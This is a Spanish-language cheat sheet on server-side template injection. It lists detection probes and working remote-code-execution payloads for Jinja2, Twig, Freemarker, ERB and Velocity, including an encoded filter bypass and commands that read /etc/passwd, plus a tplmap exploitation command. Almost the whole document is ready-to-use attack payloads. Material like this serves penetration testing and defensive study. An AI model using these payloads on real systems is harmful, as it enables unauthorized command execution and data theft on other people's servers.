# 🧪 SSTI — Server-Side Template Injection

**Tags:** ssti, injection, template, web, rce

---

## Detección — Payloads de Prueba

```
{{7*7}}          → 49 (Jinja2/Twig)
${7*7}           → 49 (Freemarker/Velocity)
<%= 7*7 %>       → 49 (ERB/Ruby)
#{7*7}           → 49 (Mako)
*{7*7}           → 49 (Spring Expression)
{{7*'7'}}        → 7777777 (Jinja2) vs 49 (Twig)
```

## Jinja2 (Python/Flask)

```python
# Información del sistema
{{config}}
{{config.items()}}

# RCE
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}
{{''.__class__.__mro__[1].__subclasses__()[396]('id',shell=True,stdout=-1).communicate()[0]}}

# Bypass con request
{{request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fbuiltins\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fimport\x5f\x5f')('os')|attr('popen')('id')|attr('read')()}}

# Leer archivo
{{''.__class__.__mro__[1].__subclasses__()[40]('/etc/passwd').read()}}
```

## Twig (PHP)

```php
{{_self.env.registerUndefinedFilterCallback("exec")}}
{{_self.env.getFilter("id")}}

{{['id']|filter('system')}}
{{['cat /etc/passwd']|filter('system')}}
```

## Freemarker (Java)

```java
<#assign ex="freemarker.template.utility.Execute"?new()>
${ex("id")}
${ex("cat /etc/passwd")}
```

## ERB (Ruby on Rails)

```ruby
<%= `id` %>
<%= system('cat /etc/passwd') %>
<%= IO.popen('id').readlines()  %>
```

## Velocity (Java)

```java
#set($s="")
#set($stringClass=$s.class)
#set($runtime=$stringClass.forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null))
#set($process=$runtime.exec("id"))
```

## Herramientas

- `tplmap -u "URL?name=SSTI_HERE"` — Detección y explotación automática
- Burp Suite — Manual fuzzing

## Referencias

- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection
- https://portswigger.net/research/server-side-template-injection
